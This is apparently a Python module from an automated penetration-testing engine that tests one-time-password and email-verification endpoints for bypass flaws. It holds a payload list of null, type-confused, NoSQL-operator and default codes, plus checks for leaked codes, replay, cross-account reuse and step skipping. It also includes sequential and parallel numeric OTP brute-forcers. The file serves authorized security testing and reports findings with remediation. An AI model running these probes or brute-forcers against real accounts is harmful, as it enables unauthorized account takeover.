"""OTP / email-verification logic bypass testing.

Pure, deterministic core for the engine's ``otp_bypass`` capability and the
browser/account-automation workflow. It drives a caller-supplied transport so
every probe is testable offline and the engine keeps its single recorded,
authenticated session.

What it tests (all evidence-backed, never inferred from a single 200):

  * **Missing / null / type-confused OTP** — an omitted field, empty string,
    JSON ``null``, boolean, array/object, numeric 0 or whitespace accepted where
    a real code must be rejected.
  * **Default / weak static codes** — ``000000``, ``123456``, repeated digits,
    etc. accepted by a verification endpoint.
  * **Arbitrary invalid code acceptance** — a random wrong code returns success.
  * **Leaked OTP** — the verification response discloses a code next to an
    "otp"/"code" keyword (or in an ``X-OTP``-style header).
  * **No rate limit / lockout** — a burst of distinct invalid codes all come
    back rejected with no 429 / lockout / "too many attempts" signal.
  * **Replay / cross-account reuse** — a valid code is accepted again, or is
    accepted by a second session/account (not bound to the account/session).
  * **Unverified step skip** — the post-verification page is reachable with the
    still-unverified session.
  * **Bounded brute force** — optional numeric brute force with a hard attempt
    cap; aborts the moment the server starts throttling.

Findings use the platform's standard finding shape so they flow through the
same evidence gate, report and scoring pipeline as every other capability.
"""

from __future__ import annotations

import re
import secrets
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any, Callable, Iterable

__all__ = [
    "is_otp_param", "is_verify_url", "infer_otp_length", "bypass_payloads",
    "is_rejected", "is_success", "is_rate_limited", "find_leaked_otp",
    "test_verification", "brute_force_otp", "synthesize_finding",
    "OTP_PARAM_NAMES",
]

OTP_PARAM_NAMES = (
    "otp", "code", "pin", "passcode", "verification_code", "verificationcode",
    "verify_code", "verifycode", "mfa_code", "mf_code", "auth_code",
    "authcode", "sms_code", "smscode", "email_code", "emailcode",
    "confirmation_code", "confirmationcode", "one_time_code", "onetimecode",
    "one_time_password", "totp", "token", "security_code", "securitycode",
    "access_code", "login_code", "signup_code", "activation_code",
)

_VERIFY_PATH_RX = re.compile(
    r"(?i)(verify|verification|otp|mfa|2fa|two[-_]?factor|confirm|activate|"
    r"validate|check[-_]?code|email[-_]?code|passcode|sms[-_]?code|"
    r"authenticate[-_]?code|challenge)")

_OTP_FIELD_RX = re.compile(
    r"(?i)(^|[_\-\[.])(otp|code|pin|passcode|totp|mfa|2fa|token|"
    r"verification|verify|confirmation|activation|security|auth|sms|email)"
    r"([_\-.\]]|$)")

_REJECT_RX = re.compile(
    r"(?i)(\binvalid\b|\bincorrect\b|\bwrong\b|\bexpired\b|not\s+(?:a\s+)?valid|"
    r"does\s+not\s+match|not\s+match(?:ed)?|mismatch|verification\s+failed|"
    r"\bfailed\b|\bfailure\b|\bdenied\b|\brejected\b|bad\s+code|"
    r"incorrect\s+(?:code|otp|pin)|invalid\s+(?:code|otp|pin|token)|"
    r"wrong\s+(?:code|otp|pin)|code\s+(?:is\s+)?(?:invalid|incorrect|expired|wrong)|"
    r"try\s+again|too\s+many|rate[\s-]?limit|already\s+(?:used|verified|claimed|redeemed)|"
    r"not\s+authori[sz]ed|\bunauthori[sz]ed\b|invalid\s+verification)")

_RATE_RX = re.compile(
    r"(?i)(too\s+many|rate[\s-]?limit|try\s+again\s+(?:later|in\s+\d)|"
    r"temporar(?:il)?y\s+(?:blocked|locked|disabled)|account\s+(?:is\s+)?locked|"
    r"locked\s+(?:out|for)|slow\s+down|exceeded|wait\s+\d+\s*(?:seconds|minutes))")

_LOCK_RX = re.compile(r"(?i)(account\s+(?:is\s+)?locked|locked\s+out|\bblocked\b|"
                      r"too\s+many\s+(?:attempts|tries|requests))")

_PENDING_RX = re.compile(
    r"(?i)(verification\s+(?:required|needed|pending|code\s+(?:sent|required))|"
    r"please\s+(?:enter|verify|confirm|provide)|"
    r"enter\s+(?:the|your)\s+(?:code|otp|pin|passcode|verification)|"
    r"verify\s+your\s+(?:email|account|identity)|"
    r"check\s+your\s+(?:email|inbox)|"
    r"(?:code|otp|link)\s+(?:has\s+been|was)\s+(?:sent|emailed)|"
    r"\"(?:success|verified|ok)\"\s*:\s*false\b)")

_LEAK_RX = re.compile(
    r"(?i)(?:verification|confirmation|security|one[\s-]?time|auth)?\s*"
    r"(?:code|otp|pin|passcode|token)\s*(?:is|:|=|\u2192|->)?\s*"
    r"[\"'`<>\s]{0,6}([0-9]{4,8})\b")

_DEFAULT_LEN = 6


def _norm_name(name: str) -> str:
    return re.sub(r"[^a-z0-9]", "", str(name or "").lower())


def is_otp_param(name: str) -> bool:
    """True when a parameter/field name looks like it carries an OTP."""
    raw = str(name or "").strip()
    if not raw:
        return False
    low = raw.lower()
    if low in OTP_PARAM_NAMES:
        return True
    compact = _norm_name(raw)
    return compact in {_norm_name(x) for x in OTP_PARAM_NAMES}


def is_verify_url(url: str) -> bool:
    """True when a URL path/query points at an OTP/verification endpoint."""
    raw = str(url or "")
    if not raw:
        return False
    try:
        from urllib.parse import urlsplit
        parts = urlsplit(raw)
        target = f"{parts.path}?{parts.query}"
    except Exception:
        target = raw
    # A plain login page is not a verification endpoint unless it carries a
    # code/otp/verify hint.
    return bool(_VERIFY_PATH_RX.search(target))


def infer_otp_length(text: str, default: int = _DEFAULT_LEN) -> int:
    """Best-effort OTP length from page markup / wording (4-8, default 6)."""
    raw = str(text or "")
    if not raw:
        return default
    for rx in (
        r"(?is)<input[^>]*(?:name|id|autocomplete)[^>]*(?:otp|code|pin|one[-_]?time)"
        r"[^>]*maxlength\s*=\s*[\"']?(\d)",
        r"(?is)<input[^>]*maxlength\s*=\s*[\"']?(\d)[\"']?[^>]*"
        r"(?:name|id|autocomplete)[^>]*(?:otp|code|pin|one[-_]?time)",
        r"(?i)(\d)\s*[- ]?\s*(?:digit|char(?:acter)?)\s*(?:code|otp|pin|passcode)",
        r"(?i)(?:code|otp|pin|passcode)\s*(?:is|of|has)?\s*(\d)\s*(?:digits|characters)",
    ):
        m = re.search(rx, raw)
        if m:
            try:
                n = int(m.group(1))
                if 4 <= n <= 8:
                    return n
            except ValueError:
                pass
    return default


def bypass_payloads(code_length: int = _DEFAULT_LEN) -> list[dict]:
    """Logic-bypass values (label, value, why) for an OTP field."""
    n = max(4, min(8, int(code_length or _DEFAULT_LEN)))
    zeros = "0" * n
    ones = "1" * n
    twos = "2" * n
    seq = ("123456" + "7890")[:n]
    desc = ("654321" + "0987")[:n]
    out: list[dict] = [
        {"label": "omitted_field", "value": None, "omit": True,
         "why": "the verification field is omitted entirely"},
        {"label": "empty_string", "value": "",
         "why": "an empty verification code is accepted"},
        {"label": "whitespace", "value": " " * 4,
         "why": "a whitespace-only verification code is accepted"},
        {"label": "json_null", "value": None,
         "why": "a JSON null verification code is accepted"},
        {"label": "string_null", "value": "null",
         "why": "'null' is accepted as a verification code"},
        {"label": "undefined", "value": "undefined",
         "why": "'undefined' is accepted as a verification code"},
        {"label": "boolean_true", "value": True,
         "why": "boolean true is accepted as a verification code"},
        {"label": "boolean_false", "value": False,
         "why": "boolean false is accepted as a verification code"},
        {"label": "zero_number", "value": 0,
         "why": "numeric zero is accepted as a verification code"},
        {"label": "empty_array", "value": [],
         "why": "an empty array is accepted as a verification code"},
        {"label": "array_with_code", "value": [zeros],
         "why": "an array value is coerced and accepted"},
        {"label": "empty_object", "value": {},
         "why": "an empty object is accepted as a verification code"},
        {"label": "nosql_ne", "value": {"$ne": None},
         "why": "a NoSQL $ne operator bypasses the code comparison"},
        {"label": "nosql_gt", "value": {"$gt": ""},
         "why": "a NoSQL $gt operator bypasses the code comparison"},
        {"label": "default_zeros", "value": zeros,
         "why": f"default code {zeros} is accepted"},
        {"label": "default_ones", "value": ones,
         "why": f"default code {ones} is accepted"},
        {"label": "default_twos", "value": twos,
         "why": f"default code {twos} is accepted"},
        {"label": "default_sequence", "value": seq,
         "why": f"default sequence {seq} is accepted"},
        {"label": "default_descending", "value": desc,
         "why": f"default sequence {desc} is accepted"},
    ]
    return out


# --------------------------------------------------------------------------- #
# Response helpers
# --------------------------------------------------------------------------- #
def _norm_resp(resp: Any) -> dict:
    if resp is None:
        return {"status": 0, "body": "", "headers": {}, "error": "no response", "raw": None}
    if isinstance(resp, dict):
        status = resp.get("status", resp.get("status_code", resp.get("code", 0)))
        body = resp.get("body", resp.get("text", ""))
        headers = resp.get("headers") or {}
        return {"status": int(status or 0), "body": str(body or ""),
                "headers": headers if isinstance(headers, dict) else {},
                "error": resp.get("error", ""), "raw": resp}
    status = getattr(resp, "status_code", getattr(resp, "status", 0)) or 0
    body = getattr(resp, "text", "") or ""
    headers = getattr(resp, "headers", {}) or {}
    try:
        headers = dict(headers)
    except Exception:
        headers = {}
    return {"status": int(status), "body": str(body), "headers": headers,
            "error": "", "raw": resp}


def _header(headers: dict, name: str) -> str:
    low = name.lower()
    for k, v in (headers or {}).items():
        if str(k).lower() == low:
            return str(v)
    return ""


def is_rejected(resp: Any) -> bool:
    """True when a verification response clearly rejects the submitted code."""
    r = _norm_resp(resp)
    status = r["status"]
    body = r["body"]
    if status in (400, 401, 403, 409, 422, 429):
        return True
    if status == 0:
        return False
    if _REJECT_RX.search(body):
        return True
    return False


def is_success(resp: Any) -> bool:
    """True when a verification response looks like a successful verification."""
    r = _norm_resp(resp)
    status = r["status"]
    if status == 0 or is_rejected(r):
        return False
    if _PENDING_RX.search(r["body"]):
        return False
    if 200 <= status < 300:
        return True
    if status in (301, 302, 303, 307, 308):
        loc = _header(r["headers"], "location").lower()
        if any(x in loc for x in ("login", "signin", "error", "fail", "verify", "otp", "code")):
            return False
        return True
    return False


def is_rate_limited(resp: Any) -> bool:
    r = _norm_resp(resp)
    if r["status"] == 429:
        return True
    if r["status"] == 503 and _header(r["headers"], "retry-after"):
        return True
    if _RATE_RX.search(r["body"]) or _LOCK_RX.search(r["body"]):
        return True
    return bool(_header(r["headers"], "retry-after"))


def find_leaked_otp(resp: Any, *, exclude: Iterable[str] = ()) -> str:
    """Return an OTP-looking code disclosed in the *response*, or ''."""
    r = _norm_resp(resp)
    excluded = {str(x) for x in (exclude or []) if x}
    body = r["body"]
    if len(body) > 200_000:
        body = body[:200_000]
    for m in _LEAK_RX.finditer(body):
        code = m.group(1)
        if code in excluded:
            continue
        # Reject obvious non-codes: version-like or years.
        if code.startswith(("19", "20")) and len(code) == 4:
            continue
        return code
    for name in ("x-otp", "x-code", "x-verification-code", "x-auth-code"):
        val = _header(r["headers"], name).strip()
        if val and val not in excluded:
            return val
    return ""


def _body_snippet(body: str, needle: str = "", width: int = 220) -> str:
    text = re.sub(r"\s+", " ", str(body or "")).strip()
    if not text:
        return "(empty body)"
    if needle:
        idx = text.lower().find(needle.lower())
        if idx >= 0:
            start = max(0, idx - width // 2)
            return "..." + text[start:start + width] + "..."
    return text[:width] + ("..." if len(text) > width else "")


def _describe_value(value: Any) -> str:
    if isinstance(value, str):
        return repr(value)
    try:
        import json
        return json.dumps(value, default=str)
    except Exception:
        return str(value)


def _default_field(base: dict | None) -> str:
    for key in (base or {}):
        if is_otp_param(key):
            return str(key)
    return "code"


# --------------------------------------------------------------------------- #
# Finding synthesis
# --------------------------------------------------------------------------- #
_SUBTYPES = {
    "missing_or_null": ("OTP verification accepts an empty/null/omitted code",
                        "critical", "WSTG-ATHN-04", "CWE-287"),
    "default_code": ("OTP verification accepts a default/static code",
                     "critical", "WSTG-ATHN-04", "CWE-287"),
    "type_confusion": ("OTP verification is bypassed with a non-string/operator value",
                       "critical", "WSTG-ATHN-04", "CWE-20"),
    "arbitrary_code": ("OTP verification accepts an arbitrary invalid code",
                       "critical", "WSTG-ATHN-04", "CWE-287"),
    "invalid_accept": ("OTP verification accepts an invalid code",
                       "high", "WSTG-ATHN-04", "CWE-287"),
    "leaked_otp": ("OTP disclosed in the verification response",
                   "critical", "WSTG-ATHN-04", "CWE-200"),
    "no_rate_limit": ("OTP verification has no rate limiting or lockout (brute-forceable)",
                      "high", "WSTG-ATHN-03", "CWE-307"),
    "cross_account_reuse": ("OTP is not bound to the account/session (cross-account reuse)",
                            "critical", "WSTG-ATHN-04", "CWE-287"),
    "replay": ("OTP remains valid after successful use (not single-use)",
               "high", "WSTG-ATHN-04", "CWE-287"),
    "skip_verification": ("Email/OTP verification step can be skipped by direct navigation",
                          "high", "WSTG-ATHN-04", "CWE-287"),
    "bruteforced": ("OTP recovered by brute force (no effective throttling)",
                    "critical", "WSTG-ATHN-03", "CWE-307"),
    "leak_unverified": ("Verification response discloses a usable OTP",
                        "critical", "WSTG-ATHN-04", "CWE-200"),
}

_REMEDIATION = {
    "missing_or_null": "Reject absent, empty, null or non-string codes server-side; only a previously issued, unexpired, unused code may verify.",
    "default_code": "Generate OTPs from a CSPRNG (never static/default values); compare in constant time and expire them quickly.",
    "type_confusion": "Require a string of the expected length/digit set; never coerce arrays/objects/booleans or pass NoSQL operators into the comparison.",
    "arbitrary_code": "Validate the submitted code against the stored code for this exact account/session; do not trust a generic success response.",
    "invalid_accept": "Validate the submitted code against the stored code for this exact account/session.",
    "leaked_otp": "Never return the OTP in the verification response body or a header; deliver it only out-of-band.",
    "no_rate_limit": "Enforce per-account and per-IP attempt limits with exponential backoff/lockout and expire the OTP after a small number of failures.",
    "cross_account_reuse": "Bind the OTP to the exact account, session and purpose; store it server-side and verify ownership on redemption.",
    "replay": "Consume (delete) the OTP atomically on first successful verification inside a transaction.",
    "skip_verification": "Gate all post-verification functionality on a server-side verified state, not on reaching a route.",
    "bruteforced": "Use a short-lived 6+ digit CSPRNG OTP with strict attempt limits and lockout.",
    "leak_unverified": "Never disclose the OTP in any API response.",
}


def synthesize_finding(subtype: str, url: str, method: str, *, field: str = "",
                       value: Any = None, evidence: str = "",
                       request: str = "", response: str = "",
                       extra_steps: list[str] | None = None,
                       severity: str = "", title: str = "") -> dict:
    """Build a standard finding dict from a confirmed OTP-bypass observation."""
    default_title, default_sev, wstg, cwe = _SUBTYPES.get(
        subtype, ("OTP verification logic flaw", "high", "WSTG-ATHN-04", "CWE-287"))
    shown = "" if value is None and "omit" not in subtype else _describe_value(value)
    param_txt = f" field '{field}'" if field else ""
    val_txt = f" value {shown}" if shown else ""
    steps = [
        f"Send a {method.upper()} request to {url} with the legitimate flow/account context{param_txt}.",
        f"Repeat the request with the bypass variant ({subtype.replace('_', ' ')}: {evidence[:160]}).",
        "Observe the server's response demonstrating the verification decision was bypassed.",
    ]
    if extra_steps:
        steps.extend(extra_steps)
    return {
        "category": "Authentication bypass",
        "title": title or default_title,
        "url": url,
        "endpoint": url,
        "method": str(method).upper(),
        "parameter": field,
        "severity": severity or default_sev,
        "confidence": "confirmed",
        "state": "confirmed",
        "validation_method": f"OTP logic bypass probe: {subtype}",
        "evidence": evidence,
        "request_evidence": request or f"{str(method).upper()} {url} ({field}={_describe_value(value)})",
        "response_evidence": response or evidence,
        "reproduction_steps": steps,
        "description": (f"{default_title}. The verification endpoint failed to enforce a "
                        f"server-side check ({evidence})."),
        "remediation": _REMEDIATION.get(subtype, "Enforce OTP validation server-side."),
        "source": "otp_bypass",
        "subtype": subtype,
        "cwe": cwe,
        "wstg": wstg,
    }


# --------------------------------------------------------------------------- #
# Main tester
# --------------------------------------------------------------------------- #
def test_verification(
    url: str,
    *,
    send: Callable[[dict], Any],
    method: str = "POST",
    field: str = "",
    base_body: dict | None = None,
    valid_code: str = "",
    code_length: int = _DEFAULT_LEN,
    max_bad_attempts: int = 18,
    check_rate_limit: bool = True,
    bypasses: bool = True,
    brute_force: bool = False,
    max_bruteforce: int = 10_000,
    other_send: Callable[[dict], Any] | None = None,
    other_base: dict | None = None,
    replay_send: Callable[[dict], Any] | None = None,
    get_url: Callable[[str], Any] | None = None,
    post_url: str = "",
    protected_markers: Iterable[str] = (),
    cancel: Callable[[], bool] | None = None,
) -> dict:
    """Run the OTP bypass battery against one verification endpoint.

    ``send(body_dict)`` performs the verification request and returns a
    response object or ``{"status", "body", "headers"}``. When ``brute_force``
    is enabled, ``max_bruteforce`` is a hard cap and throttling aborts early.
    """
    base = dict(base_body or {})
    field = field or _default_field(base)
    n = max(4, min(8, int(code_length or _DEFAULT_LEN)))
    findings: list[dict] = []
    tried = 0
    notes: list[str] = []
    rate_limited = False
    seen_shapes: dict[tuple, dict] = {}

    def _stopped() -> bool:
        return bool(cancel and cancel())

    def _add(subtype: str, *, value: Any = None, evidence: str = "",
             request: str = "", response: str = "", **kw) -> None:
        key = (subtype, field)
        if key in seen_shapes:
            row = seen_shapes[key]
            extra = _describe_value(value)
            values = row.setdefault("accepted_values", [])
            if extra not in values:
                values.append(extra)
            return
        finding = synthesize_finding(
            subtype, url, method, field=field, value=value, evidence=evidence,
            request=request, response=response, **kw)
        finding["accepted_values"] = [_describe_value(value)]
        seen_shapes[key] = finding
        findings.append(finding)

    def _request(value: Any, *, omit: bool = False, body_base: dict | None = None,
                 sender: Callable[[dict], Any] | None = None) -> tuple[dict, dict]:
        nonlocal tried
        payload = dict(base if body_base is None else body_base)
        if omit:
            payload.pop(field, None)
        else:
            payload[field] = value
        tried += 1
        raw = (sender or send)(payload)
        resp = _norm_resp(raw)
        req_txt = f"{method.upper()} {url} (field {field}={_describe_value(value) if not omit else '<omitted>'})"
        return resp, {"request": req_txt, "body": payload}

    if _stopped():
        return {"findings": [], "tested": 0, "rate_limited": False,
                "notes": ["cancelled"]}

    # Control: a random invalid code. Establishes the endpoint's rejection
    # behaviour so a success is attributable to the bypass value, not to a
    # server that always returns 200.
    wrong = "".join(secrets.choice("0123456789") for _ in range(n))
    while wrong in ("".join("0" for _ in range(n)), "123456"[:n]):
        wrong = "".join(secrets.choice("0123456789") for _ in range(n))
    control, control_ctx = _request(wrong)
    control_success = is_success(control)
    control_rejected = is_rejected(control)
    if not control["status"]:
        notes.append("control request failed (transport error)")
        return {"findings": [], "tested": tried, "rate_limited": False,
                "notes": notes, "control": control}

    if control_success:
        _add("arbitrary_code", value=wrong,
             evidence=f"A random invalid code {wrong!r} returned a success response "
                      f"(HTTP {control['status']}: {_body_snippet(control['body'])})",
             request=control_ctx["request"], response=_body_snippet(control["body"]))
    elif not control_rejected:
        notes.append("control response did not clearly reject an invalid code; "
                     "bypass verdicts require an explicit success response")

    # 1. Leak check against the control response (and any response headers).
    leak = find_leaked_otp(control, exclude=[wrong])
    if leak:
        _add("leaked_otp", value=leak,
             evidence=f"The error/verification response disclosed OTP {leak!r} "
                      f"(HTTP {control['status']}: {_body_snippet(control['body'], leak)})",
             request=control_ctx["request"], response=_body_snippet(control["body"], leak))

    # 2. Bypass variants.
    if bypasses and not _stopped():
        for variant in bypass_payloads(n):
            if _stopped():
                break
            if variant.get("omit") and all(k.lower() != field.lower() for k in base):
                # Omitting a field that was never in the baseline body is the
                # same request as the (already tested) no-code request; still
                # worth testing once if the base is non-empty.
                if not base:
                    continue
            resp, ctx = _request(variant["value"], omit=bool(variant.get("omit")))
            if is_rate_limited(resp):
                rate_limited = True
                notes.append(f"rate limited while testing {variant['label']}")
                break
            if is_success(resp) and not control_success:
                subtype = ("missing_or_null" if variant["label"] in (
                    "omitted_field", "empty_string", "whitespace", "json_null",
                    "string_null", "undefined")
                    else ("default_code" if variant["label"].startswith("default_")
                          else ("type_confusion" if isinstance(
                              variant["value"], (list, dict, bool, int))
                              or variant["label"].startswith("nosql") else
                              "invalid_accept")))
                _add(subtype, value=variant["value"],
                     evidence=f"{variant['why']} (HTTP {resp['status']}: "
                              f"{_body_snippet(resp['body'])})",
                     request=ctx["request"], response=_body_snippet(resp["body"]),
                     title=(synthesize_finding(subtype, url, method, field=field)["title"]))
                notes.append(f"accepted bypass variant: {variant['label']}")
            elif is_success(resp) and control_success and variant["label"] in (
                    "omitted_field", "empty_string", "json_null"):
                # The endpoint ignores the code entirely; already reported via
                # the arbitrary-code control.
                pass

    # 3. Rate-limit / lockout discipline: a burst of distinct invalid codes.
    if check_rate_limit and not _stopped() and max_bad_attempts > 0:
        all_ok = True
        accepted = 0
        for i in range(int(max_bad_attempts)):
            if _stopped():
                break
            code = "".join(secrets.choice("0123456789") for _ in range(n))
            resp, ctx = _request(code)
            if is_rate_limited(resp):
                rate_limited = True
                notes.append(f"rate limited after {i + 1} invalid attempts")
                break
            if is_success(resp) and not control_success:
                accepted += 1
                _add("invalid_accept", value=code,
                     evidence=f"Random invalid code {code!r} (attempt {i + 1}) returned "
                              f"success (HTTP {resp['status']}: {_body_snippet(resp['body'])})",
                     request=ctx["request"], response=_body_snippet(resp["body"]))
                all_ok = False
                break
        if all_ok and not rate_limited and not _stopped() and tried >= int(max_bad_attempts) \
                and not control_success:
            _add("no_rate_limit",
                 evidence=f"{max_bad_attempts} consecutive distinct invalid codes were all "
                          f"processed with no 429, Retry-After, lockout or rate-limit wording "
                          f"(last HTTP {control['status']}: {_body_snippet(control['body'])})",
                 request=f"{method.upper()} {url} x{max_bad_attempts} invalid codes",
                 response=f"HTTP {control['status']} rejection repeated; no throttling observed")

    # 4. Valid-code reuse tests (require a real code, e.g. from a temp inbox).
    valid_verified = False
    if valid_code and not _stopped():
        vresp, vctx = _request(valid_code)
        valid_verified = is_success(vresp)
        if not valid_verified and not is_rejected(vresp):
            notes.append("valid code response was ambiguous; reuse tests skipped")
        if valid_verified and other_send is not None:
            obase = dict(other_base if other_base is not None else base)
            if field not in obase:
                obase[field] = valid_code
            else:
                obase[field] = valid_code
            oresp = _norm_resp(other_send(obase))
            if is_success(oresp):
                _add("cross_account_reuse", value=valid_code,
                     evidence=f"A valid OTP issued for the first account/session was accepted "
                              f"by a second account/session (HTTP {oresp['status']}: "
                              f"{_body_snippet(oresp['body'])})",
                     request=f"{method.upper()} {url} (second session, {field}={valid_code})",
                     response=_body_snippet(oresp["body"]))
        if valid_verified and replay_send is not None:
            rresp = _norm_resp(replay_send(dict(base, **{field: valid_code})))
            if is_success(rresp) and not re.search(r"(?i)(already\s+(?:verified|used))", rresp["body"]):
                _add("replay", value=valid_code,
                     evidence=f"The same OTP was accepted a second time after successful use "
                              f"(HTTP {rresp['status']}: {_body_snippet(rresp['body'])})",
                     request=f"{method.upper()} {url} replay ({field}={valid_code})",
                     response=_body_snippet(rresp["body"]))

    # 5. Direct navigation past the verification step with an unverified
    #    session.
    if get_url is not None and post_url and not _stopped() and not valid_verified:
        presp = _norm_resp(get_url(post_url))
        markers = [str(m).lower() for m in (protected_markers or ()) if str(m).strip()]
        body_low = presp["body"].lower()
        hit = [m for m in markers if m in body_low]
        looks_blocked = (presp["status"] in (301, 302, 303, 401, 403, 409, 422, 429)
                         or re.search(r"(?i)(verify|verification|confirm|otp|"
                                      r"not\s+verified|unauthori[sz]ed|access\s+denied)",
                                      body_low))
        if (200 <= presp["status"] < 300 and not looks_blocked
                and (hit or not markers)):
            _add("skip_verification", value=post_url,
                 evidence=f"The post-verification page {post_url} returned HTTP "
                          f"{presp['status']} to the still-unverified session "
                          f"(matched: {', '.join(hit) if hit else 'protected content'})",
                 request=f"GET {post_url} with the unverified session",
                 response=_body_snippet(presp["body"]))

    # 6. Optional bounded brute force (numeric codes).
    brute: dict | None = None
    if brute_force and not _stopped():
        def _bf_send(code: str):
            resp, _ctx = _request(code)
            return resp
        brute = brute_force_otp(_bf_send, field=field, base_body=base,
                                length=n, max_attempts=max_bruteforce,
                                cancel=cancel)
        tried += brute.get("attempts", 0)
        if brute.get("found"):
            _add("bruteforced", value=brute["found"],
                 evidence=f"OTP brute-forced to {brute['found']!r} in {brute['attempts']} "
                          f"attempt(s); no throttling stopped the loop",
                 request=f"{method.upper()} {url} x{brute['attempts']} numeric candidates",
                 response=f"successful code {brute['found']!r} returned success")
        elif brute.get("rate_limited"):
            rate_limited = True
            notes.append(f"brute force aborted by throttling after {brute['attempts']} attempts")

    return {
        "findings": findings,
        "tested": tried,
        "rate_limited": rate_limited,
        "control": {"status": control["status"],
                    "rejected": control_rejected,
                    "body": _body_snippet(control["body"])},
        "valid_code_verified": valid_verified,
        "brute_force": brute,
        "notes": notes,
    }


def brute_force_otp(
    send_code: Callable[[str], Any],
    *,
    field: str = "code",
    base_body: dict | None = None,
    length: int = 4,
    start: int = 0,
    max_attempts: int = 10_000,
    cancel: Callable[[], bool] | None = None,
) -> dict:
    """Try numeric OTPs in order, aborting on throttling or cancel.

    ``send_code(code)`` performs one verification attempt. Hard-capped by
    ``max_attempts`` (also capped at 10**length). Returns
    ``{found, attempts, rate_limited, cancelled}``.
    """
    length = max(1, min(8, int(length or 4)))
    cap = min(int(max_attempts), 10 ** length)
    start = max(0, int(start or 0))
    attempts = 0
    for value in range(start, min(10 ** length, start + cap)):
        if cancel and cancel():
            return {"found": None, "attempts": attempts, "rate_limited": False,
                    "cancelled": True}
        code = str(value).zfill(length)
        attempts += 1
        resp = _norm_resp(send_code(code))
        if is_rate_limited(resp):
            return {"found": None, "attempts": attempts, "rate_limited": True,
                    "cancelled": False}
        if is_success(resp):
            return {"found": code, "attempts": attempts, "rate_limited": False,
                    "cancelled": False}
    return {"found": None, "attempts": attempts, "rate_limited": False,
            "cancelled": False}


def brute_force_parallel(
    send_code: Callable[[str], Any],
    *,
    length: int = 4,
    start: int = 0,
    max_attempts: int = 10_000,
    workers: int = 8,
    cancel: Callable[[], bool] | None = None,
) -> dict:
    """Concurrent bounded brute force for a race-prone verification endpoint.

    Same result shape as :func:`brute_force_otp`; stops dispatching as soon as
    a code succeeds, throttling appears, or the cap is reached.
    """
    length = max(1, min(8, int(length or 4)))
    cap = min(int(max_attempts), 10 ** length)
    start = max(0, int(start or 0))
    codes = [str(v).zfill(length)
             for v in range(start, min(10 ** length, start + cap))]
    attempts = 0
    found = ""
    rate_limited = False
    cancelled = False
    with ThreadPoolExecutor(max_workers=max(1, int(workers or 1))) as pool:
        futures = {}
        it = iter(codes)

        def _submit_next() -> bool:
            try:
                code = next(it)
            except StopIteration:
                return False
            futures[pool.submit(send_code, code)] = code
            return True

        for _ in range(max(1, int(workers or 1)) * 2):
            if not _submit_next():
                break
        while futures:
            if cancel and cancel():
                cancelled = True
                break
            done = []
            for fut in as_completed(list(futures), timeout=None):
                done.append(fut)
                break
            for fut in done:
                code = futures.pop(fut)
                attempts += 1
                try:
                    resp = _norm_resp(fut.result())
                except Exception:
                    resp = {"status": 0, "body": "", "headers": {}}
                if is_rate_limited(resp):
                    rate_limited = True
                    for f in futures:
                        f.cancel()
                    futures.clear()
                    break
                if is_success(resp):
                    found = code
                    for f in futures:
                        f.cancel()
                    futures.clear()
                    break
                if not rate_limited and not found:
                    _submit_next()
            if rate_limited or found or cancelled:
                break
    return {"found": found or None, "attempts": attempts,
            "rate_limited": rate_limited, "cancelled": cancelled}
